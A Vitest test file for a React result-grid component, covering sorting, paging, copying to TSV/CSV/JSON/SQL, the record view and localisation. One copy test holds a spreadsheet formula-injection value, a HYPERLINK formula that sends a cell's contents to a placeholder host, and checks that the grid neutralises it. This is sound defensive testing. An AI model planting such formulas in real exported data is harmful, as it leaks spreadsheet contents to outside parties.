// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { act, fireEvent, screen, waitFor, within } from '@testing-library/react';
import { chooseOption } from '@qodalis/console-kit/testing';
import ResultGrid from './ResultGrid';
import { caps, document as documentSource, mountNode, relational, resultSet, stubClipboard } from './testUtils';

let unmount: (() => void) | undefined;
let clipboard: ReturnType<typeof stubClipboard>;
beforeEach(() => {
  localStorage.clear();
  clipboard = stubClipboard();
});
afterEach(() => {
  act(() => unmount?.());
  unmount = undefined;
  clipboard.restore();
  globalThis.document.body.innerHTML = '';
});

const grid = () => screen.getByRole('grid');
const headers = () => within(grid()).getAllByRole('columnheader');
const bodyRows = () => within(grid()).getAllByRole('row').slice(1);
/** The text of each cell of each row, the row-number column left out. */
const table = () => bodyRows().map(row => within(row).getAllByRole('gridcell').slice(1).map(c => c.textContent));
const column = (i: number) => table().map(r => r[i]);
const header = (label: string, at = 0) => headers().filter(h => h.textContent?.startsWith(label))[at];
const menuItem = (name: string | RegExp) => screen.getByRole('menuitem', { name });
const openCopy = () => fireEvent.click(screen.getByRole('button', { name: 'Copy' }));

async function mountGrid(set = resultSet(['id', 'id'], [[1, 30], [2, 20], [3, 10]]), options: { source?: ReturnType<typeof relational>; table?: string } = {}) {
  const mounted = await mountNode(<ResultGrid set={set} source={options.source ?? relational()} table={options.table} exportRequest={{ query: 'SELECT 1' }} />);
  unmount = mounted.unmount;
  return mounted;
}

describe('columns with the same name', () => {
  it('shows both columns and sorts each on its own', async () => {
    await mountGrid(resultSet(['id', 'id'], [[1, 30], [2, 20], [3, 10]], { columnTypes: ['int4', 'int8'] }));
    expect(headers().filter(h => h.textContent?.includes('id'))).toHaveLength(2);
    expect(table()).toEqual([['1', '30'], ['2', '20'], ['3', '10']]);

    fireEvent.click(header('id', 1));
    expect(column(1)).toEqual(['10', '20', '30']);
    expect(header('id', 1).getAttribute('aria-sort')).toBe('ascending');
    expect(header('id', 0).getAttribute('aria-sort')).toBeNull();

    fireEvent.click(header('id', 0));
    expect(column(0)).toEqual(['1', '2', '3']);
    expect(header('id', 0).getAttribute('aria-sort')).toBe('ascending');
    expect(header('id', 1).getAttribute('aria-sort')).toBeNull();
    fireEvent.click(header('id', 0));
    expect(column(0)).toEqual(['3', '2', '1']);
    // the third click takes the sort off
    fireEvent.click(header('id', 0));
    expect(column(0)).toEqual(['1', '2', '3']);
    expect(header('id', 0).getAttribute('aria-sort')).toBeNull();
  });

  it('puts the type under each column name', async () => {
    await mountGrid(resultSet(['id', 'id'], [[1, 2]], { columnTypes: ['int4', 'int8'] }));
    expect(headers().map(h => h.textContent)).toEqual(['#', 'idint4', 'idint8']);
  });

  it('writes both columns in every copy format', async () => {
    await mountGrid(resultSet(['id', 'id'], [[1, 2]]));
    for (const [item, check] of [
      ['TSV', (text: string) => expect(text).toBe('id\tid\n1\t2')],
      ['CSV', (text: string) => expect(text).toBe('id,id\n1,2')],
      ['JSON', (text: string) => expect(JSON.parse(text)).toEqual({ columns: ['id', 'id'], rows: [[1, 2]] })],
      ['SQL INSERT', (text: string) => expect(text).toBe('INSERT INTO table_name (id, id) VALUES (1, 2);')],
    ] as const) {
      clipboard.copied.length = 0;
      openCopy();
      fireEvent.click(menuItem(`This page: ${item}`));
      await waitFor(() => expect(clipboard.copied).toHaveLength(1));
      check(clipboard.copied[0]);
    }
  });
});

describe('big numbers, bytes and nulls', () => {
  const big = '9007199254740993';

  it('right-aligns a bigint string, sorts it numerically against smaller numbers and writes it unquoted in INSERT', async () => {
    await mountGrid(resultSet(['id', 'n'], [[1, '12'], [2, big], [3, '9007199254740992'], [4, '100']], { columnTypes: ['int4', 'int8'] }), { table: 'public.items' });
    const cell = within(bodyRows()[1]).getAllByRole('gridcell')[2];
    expect(within(cell).getByText(big).className).toContain('text-right');
    expect(header('n').textContent).toContain('int8');

    fireEvent.click(header('n'));
    expect(column(1)).toEqual(['12', '100', '9007199254740992', big]);
    fireEvent.click(header('n'));
    expect(column(1)).toEqual([big, '9007199254740992', '100', '12']);

    openCopy();
    fireEvent.click(menuItem('All loaded rows: SQL INSERT'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(1));
    expect(clipboard.copied[0].split('\n').find(l => l.includes('VALUES (2,'))).toBe(`INSERT INTO public.items (id, n) VALUES (2, ${big});`);
  });

  it('shows a binary cell as its size, shows the bytes as a hex dump in the record view, and writes NULL for it in INSERT', async () => {
    // "Hello" in base64; the server says the value has 4300 bytes
    await mountGrid(resultSet(['id', 'blob'], [[1, { $binary: 'SGVsbG8=', size: 4300 }]], { columnTypes: ['int4', 'bytea'] }));
    const cells = within(bodyRows()[0]).getAllByRole('gridcell');
    expect(cells[2].textContent).toContain('4.2 KB');
    expect(within(cells[2]).getByText('binary')).toBeTruthy();

    fireEvent.click(cells[1]);
    const panel = await screen.findByRole('complementary', { name: 'Row 1' });
    expect(within(panel).getByText('4.2 KB')).toBeTruthy();
    expect(panel.textContent).not.toContain('00000000');
    fireEvent.click(within(panel).getByRole('button', { name: 'Show hex' }));
    expect(panel.querySelector('pre')?.textContent).toBe('00000000  48 65 6c 6c 6f                                    |Hello|');
    expect(within(panel).getByText('Only the first 5 bytes were sent.')).toBeTruthy();
    fireEvent.click(within(panel).getByRole('button', { name: 'Hide hex' }));
    expect(panel.querySelector('pre')).toBeNull();

    clipboard.copied.length = 0;
    fireEvent.click(within(panel).getByRole('button', { name: 'Copy' }));
    fireEvent.click(menuItem(/SQL INSERT/));
    await waitFor(() => expect(clipboard.copied).toHaveLength(1));
    expect(clipboard.copied[0]).toBe('INSERT INTO table_name (id, blob) VALUES (1, NULL); -- binary omitted');
  });

  it('puts null last whichever way the column is sorted', async () => {
    await mountGrid(resultSet(['n'], [[null], [2], [1], [null], [3]]));
    fireEvent.click(header('n'));
    expect(column(0)).toEqual(['1', '2', '3', 'NULL', 'NULL']);
    fireEvent.click(header('n'));
    expect(column(0)).toEqual(['3', '2', '1', 'NULL', 'NULL']);
  });

  it('shows a masked value dimmed with its reason and booleans as text', async () => {
    await mountGrid(resultSet(['secret', 'ok'], [['***', true]]));
    const cells = within(bodyRows()[0]).getAllByRole('gridcell');
    const masked = within(cells[1]).getByText('***');
    expect(masked.className).toContain('text-subtle');
    expect(masked.getAttribute('title')).toBe('Masked by the source');
    expect(cells[2].textContent).toBe('true');
  });
});

describe('the quick filter, paging and row numbers', () => {
  const people = resultSet(['name', 'city'], [['Alice', 'Oslo'], ['Bob', 'Rome'], ['Carol', 'oslo'], ['Dan', null]]);

  it('keeps the rows with a cell containing the text, ignoring case, and says how many are shown', async () => {
    await mountGrid(people);
    fireEvent.change(screen.getByRole('searchbox', { name: 'Filter rows…' }), { target: { value: 'OSLO' } });
    expect(column(0)).toEqual(['Alice', 'Carol']);
    expect(screen.getByText('2 of 4 shown')).toBeTruthy();
    fireEvent.change(screen.getByRole('searchbox', { name: 'Filter rows…' }), { target: { value: 'null' } });
    expect(column(0)).toEqual(['Dan']);
    fireEvent.change(screen.getByRole('searchbox', { name: 'Filter rows…' }), { target: { value: 'zzz' } });
    expect(screen.getByText('No rows')).toBeTruthy();
  });

  it('numbers the rows of the page by their place among the rows shown', async () => {
    await mountGrid(people);
    fireEvent.click(header('name'));
    fireEvent.click(header('name'));
    expect(table().map(r => r[0])).toEqual(['Dan', 'Carol', 'Bob', 'Alice']);
    expect(bodyRows().map(r => within(r).getAllByRole('gridcell')[0].textContent)).toEqual(['1', '2', '3', '4']);
  });

  it('pages 250 loaded rows in the browser and starts a new result on its first page', async () => {
    const many = (prefix: string) => resultSet(['n'], Array.from({ length: 250 }, (_, i) => [`${prefix}-${String(i).padStart(3, '0')}`]));
    const mounted = await mountGrid(many('a'));
    expect(table()).toHaveLength(20);
    expect(column(0)[0]).toBe('a-000');
    expect(screen.getByText('1–20 of 250')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Next' }));
    expect(column(0)[0]).toBe('a-020');
    expect(bodyRows()[0].getAttribute('aria-rowindex')).toBe('22');
    expect(within(bodyRows()[0]).getAllByRole('gridcell')[0].textContent).toBe('21');

    // the sizes are 20, 50, 100 and 200
    fireEvent.click(screen.getByRole('combobox', { name: /rows per page/i }));
    expect(screen.getAllByRole('option').map(o => o.textContent)).toEqual(['20', '50', '100', '200']);
    fireEvent.click(screen.getByRole('option', { name: '200' }));
    await waitFor(() => expect(table()).toHaveLength(200));
    fireEvent.click(screen.getByRole('button', { name: 'Next' }));
    expect(table()).toHaveLength(50);

    await mounted.update(<ResultGrid set={many('b')} source={relational()} />);
    await waitFor(() => expect(column(0)[0]).toBe('b-000'));
    expect(screen.getByText('1–200 of 250')).toBeTruthy();
  });

  it('says it works on the loaded rows, and when the result was cut offers Export only if the source can export', async () => {
    const cut = resultSet(['n'], [[1], [2]], { truncated: true });
    const withExport = await mountGrid(cut, { source: relational({ capabilities: caps({ export: true }) }) });
    expect(screen.getByText('Showing rows loaded from the server')).toBeTruthy();
    const note = screen.getByText('The result was cut at 2 rows. Export to get all of them.').closest('p')!;
    expect(within(note).getByRole('button', { name: 'Export' })).toBeTruthy();
    expect(screen.getAllByRole('button', { name: 'Export' })).toHaveLength(1);
    expect(screen.getByText('Truncated')).toBeTruthy();
    act(() => withExport.unmount());

    unmount = undefined;
    await mountGrid(cut, { source: relational({ capabilities: caps({ export: false }) }) });
    expect(screen.getByText('The result was cut at 2 rows.')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Export' })).toBeNull();
  });
});

describe('documents', () => {
  it('makes the columns the union of the keys of the documents', async () => {
    await mountGrid(resultSet(null, [{ _id: 1, name: 'a' }, { _id: 2, tags: ['x', 'y'] }]), { source: documentSource() });
    expect(headers().map(h => h.textContent)).toEqual(['#', '_id', 'name', 'tags']);
    expect(table()).toEqual([['1', 'a', 'NULL'], ['2', 'NULL', '["x","y"]']]);
  });

  it('offers no SQL INSERT for a source that is not relational', async () => {
    await mountGrid(resultSet(null, [{ _id: 1 }]), { source: documentSource() });
    openCopy();
    expect(screen.getAllByRole('menuitem').map(i => i.textContent)).toEqual(['This page: TSV', 'This page: CSV', 'This page: JSON', 'All loaded rows: TSV', 'All loaded rows: CSV', 'All loaded rows: JSON', 'Copy raw values']);
  });
});

describe('copy', () => {
  it('copies the page or all loaded rows as TSV and says how many', async () => {
    const mounted = await mountGrid(resultSet(['a', 'b'], Array.from({ length: 30 }, (_, i) => [i, `v${i}`])));
    openCopy();
    fireEvent.click(menuItem('This page: TSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(1));
    expect(clipboard.copied[0].split('\n')).toHaveLength(21);
    await waitFor(() => expect(mounted.state.state.notices.at(-1)).toEqual({ message: 'Rows copied: 20', kind: 'success' }));
    openCopy();
    fireEvent.click(menuItem('All loaded rows: CSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(2));
    expect(clipboard.copied[1].split('\n')).toHaveLength(31);
  });

  it('writes text that a spreadsheet would run as a formula with a leading quote, unless "Copy raw values" is on; JSON is untouched', async () => {
    await mountGrid(resultSet(['name', 'n'], [['=HYPERLINK("https://example.invalid/?"&A1,"open")', -5], ['+1+2', 3]]));
    openCopy();
    fireEvent.click(menuItem('All loaded rows: CSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(1));
    expect(clipboard.copied[0]).toBe('name,n\n"\'=HYPERLINK(""https://example.invalid/?""&A1,""open"")",-5\n\'+1+2,3');
    openCopy();
    fireEvent.click(menuItem('All loaded rows: TSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(2));
    expect(clipboard.copied[1]).toContain("\n'+1+2\t3");
    openCopy();
    fireEvent.click(menuItem('All loaded rows: JSON'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(3));
    expect(JSON.parse(clipboard.copied[2])[1].name).toBe('+1+2');
    // raw: the text as it is
    openCopy();
    fireEvent.click(menuItem('Copy raw values'));
    openCopy();
    expect(menuItem('Copy raw values').textContent).toContain('✓');
    fireEvent.click(menuItem('All loaded rows: CSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(4));
    expect(clipboard.copied[3]).toBe('name,n\n"=HYPERLINK(""https://example.invalid/?""&A1,""open"")",-5\n+1+2,3');
  });

  it('copies after the filter and the sort', async () => {
    await mountGrid(resultSet(['n'], [[3], [1], [2], [10]]));
    fireEvent.click(header('n'));
    fireEvent.click(header('n'));
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: '1' } });
    openCopy();
    fireEvent.click(menuItem('All loaded rows: CSV'));
    await waitFor(() => expect(clipboard.copied).toHaveLength(1));
    expect(clipboard.copied[0]).toBe('n\n10\n1');
  });

  it('copies the text of the focused cell with Ctrl+C', async () => {
    const mounted = await mountGrid(resultSet(['a', 'b'], [['x', null], ['y', 'z']]));
    const cells = within(bodyRows()[1]).getAllByRole('gridcell');
    cells[2].focus();
    fireEvent.keyDown(cells[2], { key: 'c', ctrlKey: true });
    await waitFor(() => expect(clipboard.copied).toEqual(['z']));
    await waitFor(() => expect(mounted.state.state.notices.at(-1)?.message).toBe('Cell copied'));
    const empty = within(bodyRows()[0]).getAllByRole('gridcell')[2];
    fireEvent.keyDown(empty, { key: 'c', metaKey: true });
    await waitFor(() => expect(clipboard.copied).toEqual(['z', 'NULL']));
  });

  it('tells the reader when the clipboard refuses', async () => {
    Object.defineProperty(navigator, 'clipboard', { value: { writeText: async () => { throw new Error('denied'); } }, configurable: true });
    const mounted = await mountGrid();
    openCopy();
    fireEvent.click(menuItem('This page: TSV'));
    await waitFor(() => expect(mounted.state.state.notices.at(-1)).toEqual({ message: 'Could not copy to the clipboard.', kind: 'error' }));
  });
});

describe('the record view', () => {
  it('shows the selected row as fields with their types, moves Previous and Next across pages and closes', async () => {
    const rows = Array.from({ length: 25 }, (_, i) => [i + 1, `name-${i + 1}`]);
    await mountGrid(resultSet(['id', 'name'], rows, { columnTypes: ['int4', 'text'] }));
    fireEvent.click(within(bodyRows()[19]).getAllByRole('gridcell')[2]);
    const panel = await screen.findByRole('complementary', { name: 'Row 20' });
    expect(within(panel).getByText('name-20')).toBeTruthy();
    expect(within(panel).getByText('int4')).toBeTruthy();
    expect(bodyRows()[19].getAttribute('aria-selected')).toBe('true');

    fireEvent.click(within(panel).getByRole('button', { name: 'Next row' }));
    const next = await screen.findByRole('complementary', { name: 'Row 21' });
    expect(within(next).getByText('name-21')).toBeTruthy();
    expect(screen.getByText('21–25 of 25')).toBeTruthy();
    fireEvent.click(within(next).getByRole('button', { name: 'Previous row' }));
    expect(await screen.findByRole('complementary', { name: 'Row 20' })).toBeTruthy();
    expect(screen.getByText('1–20 of 25')).toBeTruthy();
    expect((within(screen.getByRole('complementary')).getByRole('button', { name: 'Next row' }) as HTMLButtonElement).disabled).toBe(false);

    fireEvent.click(within(screen.getByRole('complementary')).getByRole('button', { name: /close/i }));
    expect(screen.queryByRole('complementary')).toBeNull();
  });

  it('shows long text in full, JSON as a collapsible tree open to depth two, and the full date text', async () => {
    const long = 'word '.repeat(80).trim();
    const doc = { a: { b: { c: { d: 1 } }, list: [1, 2] }, s: 'x' };
    await mountGrid(resultSet(['note', 'doc'], [[long, doc]]));
    expect(within(bodyRows()[0]).getByText(`${long.slice(0, 200)}…`, { exact: false })).toBeTruthy();
    fireEvent.click(within(bodyRows()[0]).getAllByRole('gridcell')[1]);
    const panel = await screen.findByRole('complementary');
    expect(within(panel).getByText(long)).toBeTruthy();
    // depth 0 and 1 are open, depth 2 (`b`) is shut
    expect(within(panel).getByText('s:')).toBeTruthy();
    expect(within(panel).getByRole('button', { name: 'Collapse a' }).getAttribute('aria-expanded')).toBe('true');
    expect(within(panel).getByRole('button', { name: 'Expand b' }).getAttribute('aria-expanded')).toBe('false');
    expect(within(panel).queryByText('d:')).toBeNull();
    fireEvent.click(within(panel).getByRole('button', { name: 'Expand b' }));
    fireEvent.click(within(panel).getByRole('button', { name: 'Expand c' }));
    expect(within(panel).getByText('d:')).toBeTruthy();
    fireEvent.click(within(panel).getByRole('button', { name: 'Collapse a' }));
    expect(within(panel).queryByText('s:')).not.toBeNull();
    expect(within(panel).queryByText('list:')).toBeNull();
  });

  it('copies the row from the record view', async () => {
    await mountGrid(resultSet(['a', 'b'], [[1, 'x']]));
    fireEvent.click(within(bodyRows()[0]).getAllByRole('gridcell')[1]);
    const panel = await screen.findByRole('complementary');
    fireEvent.click(within(panel).getByRole('button', { name: 'Copy' }));
    expect(screen.getAllByRole('menuitem').map(i => i.textContent)).toEqual(['Row: TSV', 'Row: CSV', 'Row: JSON', 'Row: SQL INSERT', 'Copy raw values']);
    fireEvent.click(menuItem('Row: CSV'));
    await waitFor(() => expect(clipboard.copied).toEqual(['a,b\n1,x']));
  });
});

describe('dates and the language', () => {
  it('shows a date column in the reader format with the raw value in the title', async () => {
    await mountGrid(resultSet(['at', 'day'], [['2026-03-05T14:30:00Z', '2026-03-05']], { columnTypes: ['timestamptz', 'date'] }));
    const cells = within(bodyRows()[0]).getAllByRole('gridcell');
    const at = within(cells[1]).getByTitle('2026-03-05T14:30:00Z');
    expect(at.textContent).not.toBe('2026-03-05T14:30:00Z');
    expect(at.textContent).toMatch(/2026/);
    const day = within(cells[2]).getByTitle('2026-03-05');
    expect(day.textContent).toMatch(/Mar/);
    expect(day.textContent).toMatch(/5/);
  });

  it('does not format a date-looking string in a column that is not a date column', async () => {
    await mountGrid(resultSet(['s'], [['2026-03-05']], { columnTypes: ['text'] }));
    expect(within(bodyRows()[0]).getAllByRole('gridcell')[1].textContent).toBe('2026-03-05');
  });
});

describe('the toolbar', () => {
  it('shows the rows and the time of the server, and the language of the Console', async () => {
    const mounted = await mountGrid(resultSet(['n'], [[1]], { executionTime: 1234 }));
    expect(screen.getByText('1 row')).toBeTruthy();
    expect(screen.getByText('1,234 ms')).toBeTruthy();
    act(() => mounted.unmount());
    unmount = undefined;
    const de = await mountNode(<ResultGrid set={resultSet(['n'], [[1], [2]])} source={relational()} />, { language: 'de' });
    unmount = de.unmount;
    expect(screen.getByRole('searchbox', { name: 'Zeilen filtern…' })).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Kopieren' })).toBeTruthy();
    expect(screen.getByText('Angezeigt werden die vom Server geladenen Zeilen')).toBeTruthy();
  });

  it('does not offer to choose from the page size select when everything fits one page', async () => {
    await mountGrid(resultSet(['n'], [[1]]));
    expect(screen.queryByRole('combobox', { name: /rows per page/i })).toBeNull();
  });
});

void chooseOption;
